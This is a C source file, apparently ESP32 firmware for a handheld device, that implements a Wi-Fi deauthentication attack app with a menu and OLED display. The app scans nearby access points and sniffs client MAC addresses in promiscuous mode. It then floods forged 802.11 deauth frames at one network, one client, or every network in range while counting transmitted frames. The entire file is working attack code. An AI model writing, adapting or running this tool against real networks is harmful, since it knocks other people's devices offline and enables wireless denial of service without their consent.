#include "app.h"
#include "ap_list.h"
#include "wifi_common.h"
#include "wifi_raw.h"
#include "config.h"
#include "display/ssd1306.h"
#include "ui/ui.h"
#include "esp_wifi.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/portmacro.h"
#include "esp_log.h"
#include <stdio.h>
#include <string.h>

#define DEAUTH_MAX_CLIENTS 12
#define DEAUTH_MENU_ITEMS 3

static const char *TAG = "app_deauth";

static const uint16_t s_skull[16] = {
    0x07E0, 0x1FF8, 0x3FFC, 0x7FFE, 0x7FFE, 0x67E6, 0x67E6, 0x7FFE,
    0x7E7E, 0x3FFC, 0x3FFC, 0x1FF8, 0x0FF0, 0x07E0, 0x03C0, 0x0000,
};

typedef enum {
    VIEW_MENU,
    VIEW_SCAN,
    VIEW_CLIENTS,
    VIEW_ATTACK,
} deauth_view_t;

typedef enum {
    MODE_AP,
    MODE_CLIENT,
    MODE_ALL,
} deauth_mode_t;

static wifi_ap_record_t s_aps[AP_LIST_MAX];
static int s_ap_count;
static int s_top;
static int s_sel;
static int s_menu_sel;
static int s_client_top;
static int s_client_sel;
static int s_last_client_count;
static deauth_view_t s_view;
static deauth_mode_t s_mode;

static uint8_t s_bssid[6];
static uint8_t s_target_client[6];
static bool s_target_client_valid;
static volatile uint8_t s_channel;
static char s_ssid[33];

static volatile bool s_run;
static volatile bool s_paused;
static volatile uint32_t s_frames;
static volatile uint32_t s_errors;
static volatile int s_client_count;
static uint8_t s_clients[DEAUTH_MAX_CLIENTS][6];
static TaskHandle_t s_task;
static portMUX_TYPE s_mux = portMUX_INITIALIZER_UNLOCKED;
static int64_t s_last_draw_ms;
static int s_phase;

static const char *mode_title(void)
{
    if (s_mode == MODE_CLIENT) {
        return "Deauth Client";
    }
    if (s_mode == MODE_ALL) {
        return "Deauth All";
    }
    return "Deauth AP";
}

static int snapshot_clients(uint8_t out[][6])
{
    int n;
    portENTER_CRITICAL(&s_mux);
    n = s_client_count;
    if (out && n > 0) {
        memcpy(out, s_clients, (size_t)n * 6);
    }
    portEXIT_CRITICAL(&s_mux);
    return n;
}

static void format_mac(char *out, size_t outlen, const uint8_t *mac)
{
    snprintf(out, outlen, "%02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

static void add_client(const uint8_t *mac)
{
    if (mac[0] & 0x01) {
        return;
    }
    if (memcmp(mac, s_bssid, 6) == 0) {
        return;
    }
    portENTER_CRITICAL(&s_mux);
    for (int i = 0; i < s_client_count; i++) {
        if (memcmp(s_clients[i], mac, 6) == 0) {
            portEXIT_CRITICAL(&s_mux);
            return;
        }
    }
    if (s_client_count < DEAUTH_MAX_CLIENTS) {
        memcpy(s_clients[s_client_count], mac, 6);
        s_client_count++;
    }
    portEXIT_CRITICAL(&s_mux);
}

static void rx_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    (void)type;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    if (!pkt || pkt->rx_ctrl.sig_len < 24) {
        return;
    }
    if (pkt->rx_ctrl.channel != s_channel) {
        return;
    }
    const uint8_t *f = pkt->payload;
    const uint8_t *a1 = f + 4;
    const uint8_t *a2 = f + 10;

    if (memcmp(a1, s_bssid, 6) == 0) {
        add_client(a2);
    } else if (memcmp(a2, s_bssid, 6) == 0) {
        add_client(a1);
    }
}

static void send_deauth(uint8_t *frame, uint32_t *seq,
                        const uint8_t *bssid, const uint8_t *dest, const uint8_t *src)
{
    wraw_build_deauth(frame, bssid, dest, src);
    wraw_set_seq(frame, (uint16_t)(*seq)++);
    if (wraw_send(frame, 26) != ESP_OK) {
        s_errors++;
    }
    s_frames++;
}

static void send_client_pair(uint8_t *frame, uint32_t *seq,
                             const uint8_t *bssid, const uint8_t *client)
{
    send_deauth(frame, seq, bssid, client, bssid);
    send_deauth(frame, seq, bssid, bssid, client);
}

static void deauth_task(void *arg)
{
    (void)arg;
    uint8_t frame[26];
    uint32_t seq = 0;

    while (s_run) {
        if (s_paused) {
            vTaskDelay(pdMS_TO_TICKS(5));
            continue;
        }

        if (s_mode == MODE_CLIENT) {
            if (s_target_client_valid) {
                send_client_pair(frame, &seq, s_bssid, s_target_client);
            }
        } else {
            send_deauth(frame, &seq, s_bssid, NULL, s_bssid);

            uint8_t clients[DEAUTH_MAX_CLIENTS][6];
            int n = snapshot_clients(clients);
            for (int i = 0; i < n; i++) {
                send_client_pair(frame, &seq, s_bssid, clients[i]);
            }
        }

        vTaskDelay(pdMS_TO_TICKS(2));
    }

    s_task = NULL;
    vTaskDelete(NULL);
}

static void deauth_all_task(void *arg)
{
    (void)arg;
    uint8_t frame[26];
    uint32_t seq = 0;
    int idx = 0;

    while (s_run) {
        if (s_paused) {
            vTaskDelay(pdMS_TO_TICKS(5));
            continue;
        }
        if (s_ap_count <= 0) {
            vTaskDelay(pdMS_TO_TICKS(5));
            continue;
        }
        if (idx >= s_ap_count) {
            idx = 0;
        }

        const wifi_ap_record_t *ap = &s_aps[idx];
        uint8_t ch = ap->primary ? ap->primary : 1;
        if (s_channel != ch) {
            s_channel = ch;
            wifi_set_channel(ch);
        }

        for (int k = 0; k < 3; k++) {
            send_deauth(frame, &seq, ap->bssid, NULL, ap->bssid);
        }

        idx++;
        if (idx >= s_ap_count) {
            idx = 0;
        }
        vTaskDelay(pdMS_TO_TICKS(4));
    }

    s_task = NULL;
    vTaskDelete(NULL);
}

static void draw_mode_menu(void)
{
    static const char *const items[DEAUTH_MENU_ITEMS] = {
        "Deauth AP", "Deauth Client", "Deauth All",
    };

    ssd1306_clear();
    ui_header("Deauth");
    for (int i = 0; i < DEAUTH_MENU_ITEMS; i++) {
        int y = 18 + i * 11;
        if (i == s_menu_sel) {
            ui_fill_round_rect(2, y - 1, OLED_WIDTH - 4, 10);
            ssd1306_draw_text(8, y, items[i], false);
        } else {
            ssd1306_draw_text(8, y, items[i], true);
        }
    }
    ui_footer_back("OK:select");
    ssd1306_flush();
}

static void draw_scanning(const char *title)
{
    ssd1306_clear();
    ui_header(title);
    ui_center(28, "Scanning...");
    ui_footer_back("wait...");
    ssd1306_flush();
}

static void draw_no_aps(const char *title)
{
    ssd1306_clear();
    ui_header(title);
    ui_center(30, "No networks found");
    ui_footer_back("");
    ssd1306_flush();
}

static void draw_client_list(void)
{
    char line[48];
    char mac[20];
    uint8_t clients[DEAUTH_MAX_CLIENTS][6];
    int count = snapshot_clients(clients);

    if (s_client_sel >= count) {
        s_client_sel = count > 0 ? count - 1 : 0;
    }
    if (s_client_sel < s_client_top) {
        s_client_top = s_client_sel;
    } else if (s_client_sel >= s_client_top + AP_LIST_ROWS) {
        s_client_top = s_client_sel - AP_LIST_ROWS + 1;
    }
    if (s_client_top > 0 && count > 0 && s_client_top >= count) {
        s_client_top = count - 1;
    }

    ssd1306_clear();
    ui_header("Deauth Client");

    snprintf(line, sizeof(line), "Clients:%d", count);
    ui_text(4, 12, line);

    for (int r = 0; r < AP_LIST_ROWS; r++) {
        int idx = s_client_top + r;
        if (idx >= count) {
            break;
        }
        format_mac(mac, sizeof(mac), clients[idx]);
        int y = 21 + r * 8;
        if (idx == s_client_sel) {
            ui_fill_round_rect(2, y, OLED_WIDTH - 4, 8);
            ssd1306_draw_text(4, y, mac, false);
        } else {
            ssd1306_draw_text(4, y, mac, true);
        }
    }

    if (count == 0) {
        ui_center(30, "Listening...");
    }

    ui_footer_back("OK:deauth");
    ssd1306_flush();
}

static void draw_attack(void)
{
    char line[48];
    uint32_t frames = s_frames;
    uint32_t errors = s_errors;
    int clients = s_client_count;
    int ch = s_channel;

    ssd1306_clear();
    ui_header(mode_title());

    ui_draw_bitmap16(4, 20, s_skull, false);
    if ((s_phase % 12) < 2) {
        ssd1306_fill_rect(7, 25, 2, 2, true);
        ssd1306_fill_rect(15, 25, 2, 2, true);
    }
    for (int k = 0; k < 3; k++) {
        int r = 9 + ((s_phase + k * 4) % 11);
        ui_arc(12, 28, r, -52, 52);
    }

    snprintf(line, sizeof(line), "CH:%2d", ch);
    ui_text(34, 12, line);
    snprintf(line, sizeof(line), "TX:%lu", (unsigned long)frames);
    ui_text(34, 20, line);
    if (s_mode == MODE_ALL) {
        snprintf(line, sizeof(line), "APs:%d", s_ap_count);
    } else if (s_mode == MODE_CLIENT) {
        snprintf(line, sizeof(line), "Cli:1");
    } else {
        snprintf(line, sizeof(line), "Cli:%d", clients);
    }
    ui_text(34, 28, line);
    snprintf(line, sizeof(line), "Err:%lu", (unsigned long)errors);
    ui_text(34, 36, line);
    if (s_mode == MODE_ALL) {
        ui_text(34, 44, "All APs");
    } else {
        snprintf(line, sizeof(line), "%.15s", s_ssid[0] ? s_ssid : "-");
        ui_text(34, 44, line);
    }

    if (s_paused && ((s_phase % 2) == 0)) {
        ui_fill_round_rect(34, 26, 60, 11);
        ui_center(28, "PAUSED");
    }

    ui_footer_back("OK:pause");
    ssd1306_flush();
}

static void select_ap_target(void)
{
    memcpy(s_bssid, s_aps[s_sel].bssid, 6);
    s_channel = s_aps[s_sel].primary ? s_aps[s_sel].primary : 1;
    memcpy(s_ssid, s_aps[s_sel].ssid, 32);
    s_ssid[32] = '\0';
    if (s_ssid[0] == '\0') {
        strcpy(s_ssid, "(hidden)");
    }
}

static void prepare_single_radio(void)
{
    esp_err_t err = wifi_switch_mode(WIFI_MODE_AP);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "mode switch failed: %s", esp_err_to_name(err));
    }
    wifi_ap_configure("bruce", s_channel ? s_channel : 1, true);
    wifi_set_channel(s_channel ? s_channel : 1);

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(rx_cb);
    esp_wifi_set_promiscuous(true);
}

static bool start_attack_task(TaskFunction_t fn)
{
    s_paused = false;
    s_run = true;
    if (xTaskCreate(fn, "deauth", 3072, NULL, 6, &s_task) != pdPASS) {
        ESP_LOGE(TAG, "task create failed");
        s_run = false;
        s_task = NULL;
        return false;
    }
    s_view = VIEW_ATTACK;
    s_phase = 0;
    s_last_draw_ms = 0;
    draw_attack();
    return true;
}

static void start_ap_attack(void)
{
    select_ap_target();
    s_target_client_valid = false;
    s_frames = 0;
    s_errors = 0;
    s_client_count = 0;
    memset(s_clients, 0, sizeof(s_clients));

    prepare_single_radio();
    start_attack_task(deauth_task);
}

static void enter_client_discovery(void)
{
    select_ap_target();
    s_target_client_valid = false;
    s_client_count = 0;
    memset(s_clients, 0, sizeof(s_clients));
    s_client_sel = 0;
    s_client_top = 0;
    s_last_client_count = -1;
    s_last_draw_ms = esp_timer_get_time() / 1000;

    prepare_single_radio();
    s_view = VIEW_CLIENTS;
    draw_client_list();
}

static void start_client_attack(void)
{
    uint8_t clients[DEAUTH_MAX_CLIENTS][6];
    int count = snapshot_clients(clients);
    if (s_client_sel >= count) {
        return;
    }
    memcpy(s_target_client, clients[s_client_sel], 6);
    s_target_client_valid = true;
    s_frames = 0;
    s_errors = 0;

    prepare_single_radio();
    start_attack_task(deauth_task);
}

static void start_all_attack(void)
{
    s_target_client_valid = false;
    s_client_count = 0;
    s_frames = 0;
    s_errors = 0;
    s_channel = 1;

    esp_err_t err = wifi_switch_mode(WIFI_MODE_AP);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "mode switch failed: %s", esp_err_to_name(err));
    }
    wifi_ap_configure("bruce", 1, true);
    wifi_set_channel(1);
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);

    start_attack_task(deauth_all_task);
}

static void stop_attack(void)
{
    s_run = false;
    for (int i = 0; i < 40 && s_task; i++) {
        vTaskDelay(pdMS_TO_TICKS(5));
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    wifi_switch_mode(WIFI_MODE_STA);
}

static void scan_aps_for_mode(bool blank_ssids)
{
    const char *title = mode_title();
    draw_scanning(title);
    wifi_switch_mode(WIFI_MODE_STA);
    s_ap_count = ap_list_scan(s_aps, AP_LIST_MAX);
    if (blank_ssids) {
        for (int i = 0; i < s_ap_count; i++) {
            memset(s_aps[i].ssid, 0, sizeof(s_aps[i].ssid));
        }
    }
    buttons_flush();
    s_top = 0;
    s_sel = 0;

    s_view = VIEW_SCAN;
    if (s_ap_count <= 0) {
        draw_no_aps(title);
    } else if (!blank_ssids) {
        ap_list_draw(title, s_aps, s_ap_count, s_top, s_sel);
    }
}

static void on_enter(void)
{
    s_view = VIEW_MENU;
    s_mode = MODE_AP;
    s_menu_sel = 0;
    s_top = 0;
    s_sel = 0;
    s_client_top = 0;
    s_client_sel = 0;
    s_last_client_count = -1;
    s_run = false;
    s_paused = false;
    s_task = NULL;
    s_target_client_valid = false;
    s_ssid[0] = '\0';

    draw_mode_menu();
}

static void on_leave(void)
{
    if (s_view == VIEW_ATTACK || s_view == VIEW_CLIENTS) {
        stop_attack();
    }
    s_view = VIEW_MENU;
}

static void on_event(btn_event_t evt)
{
    if (s_view == VIEW_MENU) {
        if (evt == BTN_EVT_UP) {
            s_menu_sel = (s_menu_sel + DEAUTH_MENU_ITEMS - 1) % DEAUTH_MENU_ITEMS;
            draw_mode_menu();
        } else if (evt == BTN_EVT_DOWN) {
            s_menu_sel = (s_menu_sel + 1) % DEAUTH_MENU_ITEMS;
            draw_mode_menu();
        } else if (evt == BTN_EVT_SELECT) {
            if (s_menu_sel == 0) {
                s_mode = MODE_AP;
                scan_aps_for_mode(false);
            } else if (s_menu_sel == 1) {
                s_mode = MODE_CLIENT;
                scan_aps_for_mode(false);
            } else {
                s_mode = MODE_ALL;
                scan_aps_for_mode(true);
                if (s_ap_count > 0) {
                    start_all_attack();
                }
            }
        }
        return;
    }

    if (s_view == VIEW_SCAN) {
        if (s_ap_count <= 0) {
            if (evt == BTN_EVT_UP || evt == BTN_EVT_DOWN || evt == BTN_EVT_SELECT) {
                s_view = VIEW_MENU;
                draw_mode_menu();
            }
            return;
        }
        if (evt == BTN_EVT_UP) {
            s_sel = (s_sel - 1 + s_ap_count) % s_ap_count;
        } else if (evt == BTN_EVT_DOWN) {
            s_sel = (s_sel + 1) % s_ap_count;
        } else if (evt == BTN_EVT_SELECT) {
            if (s_mode == MODE_AP) {
                start_ap_attack();
            } else {
                enter_client_discovery();
            }
            return;
        } else {
            return;
        }
        if (s_sel < s_top) {
            s_top = s_sel;
        } else if (s_sel >= s_top + AP_LIST_ROWS) {
            s_top = s_sel - AP_LIST_ROWS + 1;
        }
        ap_list_draw(mode_title(), s_aps, s_ap_count, s_top, s_sel);
        return;
    }

    if (s_view == VIEW_CLIENTS) {
        int count = snapshot_clients(NULL);
        if (count <= 0) {
            return;
        }
        if (evt == BTN_EVT_UP) {
            s_client_sel = (s_client_sel - 1 + count) % count;
            draw_client_list();
        } else if (evt == BTN_EVT_DOWN) {
            s_client_sel = (s_client_sel + 1) % count;
            draw_client_list();
        } else if (evt == BTN_EVT_SELECT) {
            start_client_attack();
        }
        return;
    }

    if (s_view == VIEW_ATTACK) {
        if (evt == BTN_EVT_SELECT) {
            s_paused = !s_paused;
            draw_attack();
        }
    }
}

static void on_tick(void)
{
    int64_t now_ms = esp_timer_get_time() / 1000;
    if (s_view == VIEW_ATTACK) {
        if (now_ms - s_last_draw_ms >= 100) {
            s_last_draw_ms = now_ms;
            s_phase++;
            draw_attack();
        }
    } else if (s_view == VIEW_CLIENTS) {
        if (now_ms - s_last_draw_ms >= 100) {
            s_last_draw_ms = now_ms;
            int count = snapshot_clients(NULL);
            if (count != s_last_client_count) {
                s_last_client_count = count;
                draw_client_list();
            }
        }
    }
}

const app_t app_deauth = {
    .name = "Deauth",
    .enter = on_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};
